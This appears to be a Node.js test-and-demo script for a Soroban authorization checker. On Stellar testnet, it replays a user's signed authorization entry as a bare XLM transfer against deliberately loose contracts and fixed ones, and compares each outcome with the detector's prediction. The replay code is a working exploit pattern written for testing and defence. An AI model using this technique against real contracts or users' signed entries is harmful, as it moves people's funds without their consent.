// Shows stray authorizations being used on Stellar testnet, and the same attempts failing against
// the fixed contracts. Creates its own accounts, funds them with friendbot and forgets the keys.
// Before each attempt it asks `strayauth replay` for a prediction, and compares the two.
//
// Usage: node stray.mjs [DIR_WITH_WASM]   (default: ../../target/specimens)
// Needs scripts/build-wasm.sh and `cargo build -p strayauth-cli` to have run first. Set STRAYAUTH to
// use a program from somewhere else.
import { spawnSync } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import {
  Address,
  Asset,
  Contract,
  Keypair,
  Networks,
  Operation,
  TransactionBuilder,
  authorizeEntry,
  nativeToScVal,
  rpc,
  scValToNative,
} from "@stellar/stellar-sdk";

const RPC_URL = "https://soroban-testnet.stellar.org";
const NETWORK = Networks.TESTNET; // Fixed on purpose. This demo must never run on mainnet.
const STROOPS = 10_000_000n; // 1 XLM
const fromRoot = (path) => fileURLToPath(new URL(`../../${path}`, import.meta.url));
const wasmDir = process.argv[2] ?? fromRoot("target/specimens");
const strayauth = process.env.STRAYAUTH ?? fromRoot("target/debug/strayauth");

const server = new rpc.Server(RPC_URL);
const user = Keypair.random();
const stranger = Keypair.random();
const merchant = Keypair.random();
const xlm = Asset.native().contractId(NETWORK);
const userVal = new Address(user.publicKey()).toScVal();
const xlmVal = new Address(xlm).toScVal();
const amount = nativeToScVal(STROOPS, { type: "i128" });
const ORDER = nativeToScVal(1n, { type: "u64" });

// What the user signs for, where the money goes, and what they should have got for it.
const scenarios = {
  vault: {
    constructor: () => [xlmVal],
    prepare: async () => {},
    call: (id) => new Contract(id).call("deposit", userVal, amount),
    receiver: (id) => new Address(id).toScVal(),
    owed: async (id) => `${await read(id, "shares", userVal)} shares`,
  },
  checkout: {
    constructor: () => [xlmVal, new Address(merchant.publicKey()).toScVal()],
    prepare: (id) => send(new Contract(id).call("open", ORDER, amount), merchant),
    call: (id) => new Contract(id).call("pay", userVal, ORDER),
    receiver: () => new Address(merchant.publicKey()).toScVal(),
    owed: async (id) => `order paid: ${await read(id, "is_paid", ORDER)}`,
  },
};

async function fund(key) {
  const response = await fetch(`https://friendbot.stellar.org/?addr=${key.publicKey()}`);
  if (!response.ok) throw new Error(`friendbot answered ${response.status}; try again later`);
}

async function build(operation, key) {
  const account = await server.getAccount(key.publicKey());
  return new TransactionBuilder(account, { fee: "2000000", networkPassphrase: NETWORK })
    .addOperation(operation)
    .setTimeout(60)
    .build();
}

async function send(operation, key) {
  const tx = await server.prepareTransaction(await build(operation, key));
  tx.sign(key);
  const sent = await server.sendTransaction(tx);
  if (sent.status === "ERROR") throw new Error("the network rejected the transaction");
  const done = await server.pollTransaction(sent.hash, { attempts: 30 });
  if (done.status !== "SUCCESS") throw new Error(`transaction ${sent.hash} ended as ${done.status}`);
  return { hash: sent.hash, value: done.returnValue };
}

async function read(contract, method, ...args) {
  const tx = await build(new Contract(contract).call(method, ...args), stranger);
  const result = await server.simulateTransaction(tx);
  if (rpc.Api.isSimulationError(result)) throw new Error(result.error);
  return scValToNative(result.result.retval);
}

/** What `strayauth replay` says about a transaction that nobody has signed. */
function predict(xdr) {
  const args = ["replay", "--format", "json", "--rpc-url", RPC_URL];
  const run = spawnSync(strayauth, args, { input: xdr, encoding: "utf8" });
  if (run.error) throw new Error(`cannot run ${strayauth}: build it with cargo build -p strayauth-cli`);
  if (run.status > 1 || run.status === null) throw new Error(`strayauth: ${run.stderr}`);
  return JSON.parse(run.stdout).findings[0].verdict;
}

async function deploy(name, constructorArgs) {
  const wasm = readFileSync(join(wasmDir, `${name}.wasm`));
  const wasmHash = createHash("sha256").update(wasm).digest();
  await send(Operation.uploadContractWasm({ wasm }), stranger);
  const created = await send(
    Operation.createCustomContract({
      address: new Address(stranger.publicKey()),
      wasmHash,
      salt: randomBytes(32),
      constructorArgs,
    }),
    stranger,
  );
  const id = scValToNative(created.value);
  console.log(`  contract  ${id}\n  wasm hash ${wasmHash.toString("hex")}`);
  return id;
}

/** Returns whether the network behaved as expected and as predicted. */
async function attempt(kind, variant) {
  const name = `${kind}_${variant}`;
  const scenario = scenarios[kind];
  console.log(`\n${name}`);
  const id = await deploy(name, scenario.constructor());
  await scenario.prepare(id);
  const receiver = scenario.receiver(id);

  // A relayer pays the fee, so the user signs an authorization entry and not the transaction.
  const intended = await build(scenario.call(id), stranger);
  console.log(`  call      ${intended.toXDR()}`);
  const predicted = predict(intended.toXDR());
  console.log(`  predicted ${predicted}`);
  const simulated = await server.simulateTransaction(intended, undefined, "record_allow_nonroot");
  if (rpc.Api.isSimulationError(simulated)) throw new Error(simulated.error);
  const { sequence } = await server.getLatestLedger();
  const signed = await authorizeEntry(simulated.result.auth[0], user, sequence + 100, NETWORK);

  // The stranger ignores the contract and submits only the transfer, with the user's signed entry.
  const transfer = Operation.invokeContractFunction({
    contract: xlm,
    function: "transfer",
    args: [userVal, receiver, amount],
    auth: [signed],
  });
  const before = await read(xlm, "balance", receiver);
  let accepted = false;
  try {
    const { hash } = await send(transfer, stranger);
    accepted = true;
    console.log(`  transfer  accepted without the call`);
    console.log(`            https://stellar.expert/explorer/testnet/tx/${hash}`);
  } catch (error) {
    console.log(`  transfer  refused: ${String(error.message).split("\n")[0].slice(0, 120)}`);
  }
  const moved = (await read(xlm, "balance", receiver)) - before;
  console.log(`  moved     ${moved} stroops from the user`);
  console.log(`  user has  ${await scenario.owed(id)}`);
  const expected = variant === "loose";
  return accepted === expected && moved === (expected ? STROOPS : 0n) &&
    predicted === (expected ? "detached" : "tied");
}

console.log("Funding three throwaway testnet accounts");
await Promise.all([fund(user), fund(stranger), fund(merchant)]);
const results = [];
for (const kind of Object.keys(scenarios)) {
  for (const variant of ["loose", "tied"]) results.push(await attempt(kind, variant));
}
const good = results.filter(Boolean).length;
console.log(`\n${good} of ${results.length} contracts behaved as expected and as strayauth predicted.`);
if (good !== results.length) process.exit(1);
